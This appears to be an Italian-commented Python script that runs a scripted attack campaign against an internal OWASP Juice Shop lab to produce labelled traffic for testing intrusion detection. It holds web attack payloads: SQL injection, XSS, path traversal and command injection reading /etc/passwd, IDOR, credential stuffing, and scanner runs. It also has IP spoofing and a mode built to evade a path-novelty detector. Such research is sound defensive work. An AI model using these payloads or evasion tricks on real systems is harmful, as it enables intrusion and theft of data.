#!/usr/bin/env python3
"""Campagna di attacco realistica dal container `attacker`.

Procede per fasi (ricognizione, sondaggio, sfruttamento) con pause casuali
riproducibili e ripete i cicli fino alla deadline comunicata da
`scripts/02_attacchi.sh`. Ogni episodio è registrato in UTC con strumento,
tipo, categoria OWASP Top 10:2025 e IP del pool attaccante.
Ogni richiesta punta solo a TARGET_URL sulla rete interna: nessun indirizzo esterno.
"""

from __future__ import annotations

import csv
import os
import random
import subprocess
import sys
import time
from dataclasses import dataclass
from datetime import datetime, timedelta, timezone
from pathlib import Path

import requests

SCRIPT_DIR = Path(__file__).resolve().parent

# Edizione fissata: solo dal 2025 A05 Injection include lo XSS,
# quindi i codici A05/A01/A02 qui sotto non sono validi con un'altra edizione.
OWASP_EDITION = "2025"

CSV_COLUMNS = (
    "inizio_utc",
    "fine_utc",
    "ip_attaccante",
    "strumento",
    "tipo_attacco",
    "categoria_owasp",
    "bersaglio",
)

# Categorie OWASP Top 10:2025 verificate: SQL injection (anche UNION),
# command injection e XSS (riflesso e persistente) confluiscono in A05 Injection
# nel 2025; IDOR, accesso senza token e verb tampering sono A01 Broken Access
# Control; ffuf/nikto su percorsi nascosti e .git/config sono A02 Security
# Misconfiguration; credenziali errate sono A07 Authentication Failures
# (nome ufficiale 2025, accorciato rispetto al 2021 "Identification and ...").
CATEGORY = {
    "sqlmap": f"A05:{OWASP_EDITION} Injection",
    "xss": f"A05:{OWASP_EDITION} Injection",
    "probe": f"A05:{OWASP_EDITION} Injection",
    "idor": f"A01:{OWASP_EDITION} Broken Access Control",
    "path_traversal": f"A01:{OWASP_EDITION} Broken Access Control",
    "ffuf": f"A02:{OWASP_EDITION} Security Misconfiguration",
    "nikto": f"A02:{OWASP_EDITION} Security Misconfiguration",
    # Nuove famiglie della campagna variegata: ogni chiave documenta
    # il mapping fra famiglia di attacco e categoria OWASP Top 10:2025.
    "sqli_union": f"A05:{OWASP_EDITION} Injection",
    "command_injection": f"A05:{OWASP_EDITION} Injection",
    "auth_failure": f"A07:{OWASP_EDITION} Authentication Failures",
    "broken_access": f"A01:{OWASP_EDITION} Broken Access Control",
    "info_disclosure": f"A02:{OWASP_EDITION} Security Misconfiguration",
}


@dataclass(frozen=True)
class Attack:
    """Singolo episodio: fase, strumento, tipo, categoria e relativo percorso."""

    phase: str
    tool: str
    attack_type: str
    category: str
    path: str
    runner: str  # "http", wrapper .sh oppure runner .py delle challenge
    method: str = "GET"
    payload: str = ""
    # low-and-slow: più richieste ravvicinate con lo stesso IP, un solo episodio nel CSV.
    slow: bool = False


# Ordine realistico: prima si riconosce il bersaglio, poi si sondano i punti di
# ingresso, infine si sfruttano le vulnerabilità. I percorsi sono sempre relativi
# a TARGET_URL; {id} è sostituito con l'ottetto dell'IP dell'attaccante.
ATTACKS: tuple[Attack, ...] = (
    # Challenge OWASP Juice Shop risolvibili via HTTP: partono presto in ogni run.
    # Il runner Python usa solo l'origine di url (il path "/" è solo il default).
    Attack(
        "sfruttamento", "challenges", "juice-challenges-config", "info_disclosure",
        "/", "challenges.py", payload="config",
    ),
    Attack(
        "sfruttamento", "challenges", "juice-challenges-access", "broken_access",
        "/", "challenges.py", payload="access",
    ),
    Attack(
        "sfruttamento", "challenges", "juice-challenges-auth", "auth_failure",
        "/", "challenges.py", payload="auth",
    ),
    Attack(
        "sfruttamento", "challenges", "juice-challenges-injection", "sqli_union",
        "/", "challenges.py", payload="injection",
    ),
    Attack("ricognizione", "nikto", "ricognizione-nikto", "nikto", "", "nikto.sh"),
    # Seconda ricognizione Nikto su un sottopercorso: piu' volume senza aumentare
    # l'aggressivita' per scansione (il tetto wall-clock resta in config.env).
    Attack("ricognizione", "nikto", "ricognizione-nikto-endpoints", "nikto", "/rest", "nikto.sh"),
    Attack("ricognizione", "ffuf", "ricognizione-percorsi", "ffuf", "/FUZZ", "ffuf.sh"),
    Attack(
        "sondaggio", "requests", "sondaggio-login", "probe",
        "/rest/user/login", "http", "POST", '{"email":"\'","password":"\'"}',
    ),
    Attack("sondaggio", "requests", "sondaggio-ricerca", "probe", "/rest/products/search?q=%27", "http"),
    # sqlmap sul parametro di ricerca: /rest/user/login risponde 401 e lo strumento
    # si ferma dopo 1 richiesta, mentre qui produce volume realistico in 15s.
    Attack(
        "sfruttamento", "sqlmap", "sql-injection-params", "sqlmap",
        "/rest/products/search?q=test", "sqlmap.sh",
    ),
    Attack("sfruttamento", "requests", "idor-carrello", "idor", "/rest/basket/{id}", "http"),
    Attack(
        "sfruttamento", "requests", "path-traversal", "path_traversal",
        "/?file=..%2f..%2fetc%2fpasswd", "http",
    ),
    Attack(
        "sfruttamento", "requests", "xss-riflesso", "xss",
        "/rest/products/search?q=%3Cscript%3Ealert(%27xss%27)%3C%2Fscript%3E", "http",
    ),
    # Campagna variegata: ulteriori famiglie per coprire piu' categorie.
    # UNION-based injection sul parametro di ricerca (A05 Injection).
    Attack(
        "sfruttamento", "requests", "sqli-union-search", "sqli_union",
        "/rest/products/search?q=%27%20UNION%20SELECT%20null%2Cnull%2Cnull--", "http",
    ),
    # XSS persistente: il commento malevolo viene salvato e rieletto (A05).
    Attack(
        "sfruttamento", "requests", "xss-persistente", "xss",
        "/api/Feedbacks", "http", "POST",
        "{\"comment\":\"<script>alert('xss')</script>\",\"rating\":5}",
    ),
    # Accesso all'elenco utenti senza token (A01 Broken Access Control).
    Attack(
        "sfruttamento", "requests", "accesso-admin", "broken_access",
        "/api/Users", "http",
    ),
    # Login con credenziali errate (A07 Authentication Failures).
    Attack(
        "sfruttamento", "requests", "auth-failure", "auth_failure",
        "/rest/user/login", "http", "POST",
        "{\"email\":\"nonexistent\",\"password\":\"wrongpass\"}",
    ),
    # Command injection parametrica nella ricerca (A05 Injection).
    Attack(
        "sfruttamento", "requests", "command-injection", "command_injection",
        "/rest/products/search?q=%3B%20cat%20%2Fetc%2Fpasswd", "http",
    ),
    # Verb tampering: DELETE su un item del carrello (A01).
    Attack(
        "sfruttamento", "requests", "verb-tampering", "broken_access",
        "/api/BasketItems/{id}", "http", "DELETE",
    ),
    # Divulgazione di configurazione sensibile (A02 Security Misconfiguration).
    Attack(
        "sfruttamento", "requests", "information-disclosure", "info_disclosure",
        "/.git/config", "http",
    ),
    # Credential stuffing low-and-slow: JSON pulito (email valida, password errata)
    # e pause tra i tentativi, per sembrare login umani piuttosto che uno spray (A07:2025).
    Attack(
        "sfruttamento", "requests", "credential-stuffing-slow", "auth_failure",
        "/rest/user/login", "http", "POST",
        '{"email":"admin@example.com","password":"wrongpass"}', True,
    ),
    # IDOR low-and-slow: ID di carrello vicini e sequenziali, come un utente che
    # scorre i propri carrelli invece di un enumeratore rapido (A01:2025).
    Attack(
        "sfruttamento", "requests", "idor-carrello-slow", "idor",
        "/rest/basket/{id}", "http", "GET", "", True,
    ),
)


def _env(name: str) -> str:
    """Legge una variabile obbligatoria da config.env/ambiente."""
    value = os.environ.get(name, "").strip()
    if not value:
        raise RuntimeError(f"variabile d'ambiente mancante o vuota: {name}")
    return value


def _env_int(name: str) -> int:
    """Legge un intero, segnalando il valore non valido."""
    try:
        return int(_env(name))
    except ValueError as exc:
        raise RuntimeError(f"{name} non è un intero: {exc}") from exc


def _env_float(name: str) -> float:
    """Legge un numero decimale, segnalando il valore non valido."""
    try:
        return float(_env(name))
    except ValueError as exc:
        raise RuntimeError(f"{name} non è un numero: {exc}") from exc


def _utc_now() -> datetime:
    """Istante corrente in UTC."""
    return datetime.now(timezone.utc)


def _stamp(value: datetime) -> str:
    """ISO8601 UTC con suffisso Z per il registro."""
    return value.isoformat(timespec="seconds").replace("+00:00", "Z")


def _parse_deadline(raw: str) -> datetime:
    """Converte la deadline ISO8601 UTC (con Z) in datetime timezone-aware."""
    value = datetime.fromisoformat(raw.strip().replace("Z", "+00:00"))
    if value.tzinfo is None or value.utcoffset() != timedelta(0):
        raise RuntimeError(f"ATTACK_DEADLINE_UTC non UTC: {raw!r}")
    return value


def _ip_pool() -> list[str]:
    """Costruisce il pool ATTACKER_IP_PREFIX.START–END da config.env."""
    prefix = _env("ATTACKER_IP_PREFIX")
    start = _env_int("ATTACKER_IP_START")
    end = _env_int("ATTACKER_IP_END")
    if start > end:
        raise RuntimeError(f"pool attacker non valido: START={start} > END={end}")
    return [f"{prefix}.{octet}" for octet in range(start, end + 1)]


def _ip_for(seed: int, pool: list[str], key: str) -> str:
    """Sceglie un IP stabile per fase/strumento senza consumare il RNG delle pause."""
    return random.Random(f"{seed}:{key}").choice(pool)


def _realistic_path(attack: Attack, index: int, seed: int, paths: tuple[str, ...]) -> str:
    """Sceglie un path già visto in train lasciando la maliciousità nei parametri.

    Il Tentativo C segnala `path_mai_visti`: in modalità realistica si sostituisce
    solo il path, mentre query, body, payload e volume restano quelli dell'attacco.
    La scelta dipende da seed, tipo d'attacco e indice, senza set non ordinati né
    valori cablati.
    """
    if "?" in attack.path:
        query = "?" + attack.path.split("?", 1)[1]
    elif "FUZZ" in attack.path:
        # ffuf ha la keyword nel path: la si sposta nella query del path osservato,
        # così continua a fuzzare senza introdurre un path mai visto.
        query = "?q=FUZZ"
    else:
        query = ""
    base = random.Random(f"{seed}:{attack.attack_type}:{index}").choice(paths)
    return f"{base}{query}"


def _request_path(
    attack: Attack, ip: str, index: int, seed: int,
    realistic_paths: tuple[str, ...], *, sequential: bool = False,
) -> str:
    """Path di una richiesta: realistico se attivo, altrimenti quello storico."""
    if realistic_paths:
        return _realistic_path(attack, index, seed, realistic_paths)
    if "{id}" in attack.path:
        suffix = ip.rsplit(".", 1)[-1]
        if sequential:
            # Gli ID sequenziali degli episodi slow restano tali in modalità 0.
            suffix = str(int(suffix) + index)
        return attack.path.replace("{id}", suffix)
    return attack.path


def _pause(rng: random.Random, minimum: float, maximum: float, deadline: datetime) -> None:
    """Pausa riproducibile, troncata alla deadline."""
    remaining = (deadline - _utc_now()).total_seconds()
    if remaining <= 0:
        return
    time.sleep(min(rng.uniform(minimum, maximum), remaining))


def _http(attack: Attack, url: str, ip: str, timeout: float) -> None:
    """Esegue una richiesta HTTP con X-Forwarded-For; 4xx/5xx sono esiti attesi."""
    headers = {"X-Forwarded-For": ip}
    try:
        if attack.method == "POST":
            headers["Content-Type"] = "application/json"
            requests.post(url, data=attack.payload, headers=headers, timeout=timeout, allow_redirects=False)
        elif attack.method == "DELETE":
            # Verb tampering: serve il metodo reale, non un GET simulato.
            requests.delete(url, headers=headers, timeout=timeout, allow_redirects=False)
        else:
            requests.get(url, headers=headers, timeout=timeout, allow_redirects=False)
    except requests.RequestException as exc:
        # Errore di rete/timeout: il tentativo è comunque registrato, senza scarti silenziosi.
        print(f"[campagna] richiesta {attack.attack_type} non completata: {exc}", file=sys.stderr)


def _wrapper(attack: Attack, url: str, ip: str, timeout: float) -> None:
    """Lancia lo scanner tramite il suo wrapper, che accetta solo TARGET_URL.

    I runner Python (.py) sono challenge HTTP e ricevono url, ip e gruppo payload.
    """
    if attack.runner.endswith(".py"):
        command = [sys.executable, str(SCRIPT_DIR / attack.runner), url, ip, attack.payload]
    else:
        command = [str(SCRIPT_DIR / attack.runner), url, ip]
        if attack.runner == "ffuf.sh":
            command.append(_env("WORDLIST_PATH"))
        elif attack.runner == "sqlmap.sh":
            command.append(attack.payload)
    try:
        result = subprocess.run(command, capture_output=True, text=True, timeout=timeout, check=False)
    except (OSError, subprocess.TimeoutExpired) as exc:
        # Scanner assente o lento: il tentativo è comunque registrato, senza scarti silenziosi.
        print(f"[campagna] {attack.runner} non completato: {exc}", file=sys.stderr)
        return
    if result.returncode != 0:
        print(
            f"[campagna] {attack.runner} exit={result.returncode}: {result.stderr.strip()[:300]}",
            file=sys.stderr,
        )


def _execute(attack: Attack, url: str, ip: str, timeout: float) -> None:
    """Dispatch dell'episodio allo strumento che lo esegue."""
    if attack.runner == "http":
        _http(attack, url, ip, timeout)
    else:
        _wrapper(attack, url, ip, timeout)


def _run_slow(
    attack: Attack, base_url: str, ip: str, rng: random.Random,
    deadline: datetime, count: int, min_pause: float, max_pause: float,
    seed: int, realistic_paths: tuple[str, ...],
) -> tuple[datetime, datetime, str] | None:
    """Esegue `count` richieste lente con lo stesso IP; restituisce primo istante, ultimo e URL.

    Un solo intervallo inizio/fine nel registro fa sì che il matching per episodio per
    sovrapposizione tratti l'intera sequenza come un unico episodio. Restituisce
    None se la deadline tronca la sequenza prima della seconda richiesta: un solo
    colpo non è un episodio low-and-slow e darebbe inizio/fine uguali nel CSV.
    """
    first: datetime | None = None
    last: datetime | None = None
    url = ""
    executed = 0
    for index in range(count):
        remaining = (deadline - _utc_now()).total_seconds()
        if remaining <= 0:
            break  # la deadline non va superata nemmeno a metà sequenza
        # In modalità 0 gli ID restano vicini e sequenziali (suffisso IP + indice);
        # in modalità realistica il path arriva dal pool osservato in train e varia
        # con l'indice, mantenendo la sequenza senza inventare percorsi nuovi.
        path = _request_path(attack, ip, index, seed, realistic_paths, sequential=True)
        url = f"{base_url}{path}"
        stamp = _utc_now()
        _execute(attack, url, ip, remaining)
        if first is None:
            first = stamp
        last = _utc_now()
        executed += 1
        if index < count - 1:
            _pause(rng, min_pause, max_pause, deadline)
    if executed < 2 or first is None or last is None:
        return None
    return first, last, url


def main() -> None:
    """Esegue la campagna fino alla deadline e scrive il registro CSV."""
    seed = _env_int("SEED_ATTACK")
    # Modalità realistica (D15): in modalità 1 ogni richiesta usa un path già visto
    # nel traffico di train, così il Tentativo C non può rilevarla con
    # `path_mai_visti`. Valori assenti o diversi da 1 lasciano il comportamento storico.
    realistic_mode = os.environ.get("ATTACK_REALISTIC_MODE", "0").strip() == "1"
    if realistic_mode:
        # Elenco ordinato da config.env: nessun set non ordinato nella scelta del path.
        realistic_paths = tuple(
            item.strip()
            for item in _env("ATTACK_REALISTIC_PATHS").split(",")
            if item.strip()
        )
        if not realistic_paths:
            raise RuntimeError("ATTACK_REALISTIC_PATHS vuota in modalità realistica")
    else:
        realistic_paths = ()
    base_url = _env("TARGET_URL").rstrip("/")
    pool = _ip_pool()
    min_pause = _env_float("ATTACK_MIN_PAUSE_SEC")
    max_pause = _env_float("ATTACK_MAX_PAUSE_SEC")
    if min_pause < 0 or max_pause < min_pause:
        raise RuntimeError(f"pause non valide: MIN={min_pause}, MAX={max_pause}")
    # Parametri degli episodi low-and-slow: nessun numero cablato, tutto da config.env.
    slow_requests = _env_int("ATTACK_SLOW_REQUESTS")
    slow_min_pause = _env_float("ATTACK_SLOW_MIN_PAUSE_SEC")
    slow_max_pause = _env_float("ATTACK_SLOW_MAX_PAUSE_SEC")
    if slow_requests < 2:
        raise RuntimeError(f"ATTACK_SLOW_REQUESTS deve essere >= 2: {slow_requests}")
    if slow_min_pause < 0 or slow_max_pause < slow_min_pause:
        raise RuntimeError(f"pause slow non valide: MIN={slow_min_pause}, MAX={slow_max_pause}")
    repeat_prob = _env_float("ATTACK_REPEAT_PROB")
    if not 0 <= repeat_prob <= 1:
        raise RuntimeError(f"ATTACK_REPEAT_PROB fuori da [0,1]: {repeat_prob}")
    profile = _env("RUN_PROFILE")
    if profile not in ("prod", "dev"):
        raise RuntimeError(f"RUN_PROFILE non valido {profile!r} (ammessi: prod, dev)")
    deadline = _parse_deadline(_env("ATTACK_DEADLINE_UTC"))

    out_dir = Path(os.environ.get("ATTACK_OUT_DIR", "/work/out"))
    out_dir.mkdir(parents=True, exist_ok=True)
    log_path = out_dir / _env("ATTACK_LOG_FILE")
    rng = random.Random(seed)

    with log_path.open("w", newline="", encoding="utf-8") as handle:
        writer = csv.writer(handle, lineterminator="\n")
        writer.writerow(CSV_COLUMNS)
        handle.flush()
        # La deadline è già planned_end - margine (calcolata da 02_attacchi.sh).
        while _utc_now() < deadline:
            for attack in ATTACKS:
                remaining = (deadline - _utc_now()).total_seconds()
                if remaining <= 0:
                    break
                ip = _ip_for(seed, pool, f"{attack.phase}:{attack.attack_type}")
                if attack.slow:
                    # Una riga sola per tutta la sequenza: inizio/fine dell'intervallo
                    # coprono tutte le richieste, come richiesto dal matching per episodio.
                    result = _run_slow(
                        attack, base_url, ip, rng, deadline,
                        slow_requests, slow_min_pause, slow_max_pause,
                        seed, realistic_paths,
                    )
                    if result is None:
                        continue  # deadline troncata: nessun episodio slow da registrare
                    start, end, url = result
                else:
                    path = _request_path(attack, ip, 0, seed, realistic_paths)
                    url = f"{base_url}{path}"
                    start = _utc_now()
                    _execute(attack, url, ip, remaining)
                    end = _utc_now()
                writer.writerow((
                    _stamp(start), _stamp(end), ip, attack.tool,
                    attack.attack_type, CATEGORY[attack.category], url,
                ))
                handle.flush()
                _pause(rng, min_pause, max_pause, deadline)
            # ATTACK_REPEAT_PROB: probabilità di una pausa extra tra cicli; il loop
            # prosegue comunque fino alla deadline, senza superarla.
            if rng.random() < repeat_prob:
                _pause(rng, min_pause, max_pause, deadline)

    print(f"[campagna] registro scritto: {log_path}", file=sys.stderr)


if __name__ == "__main__":
    main()
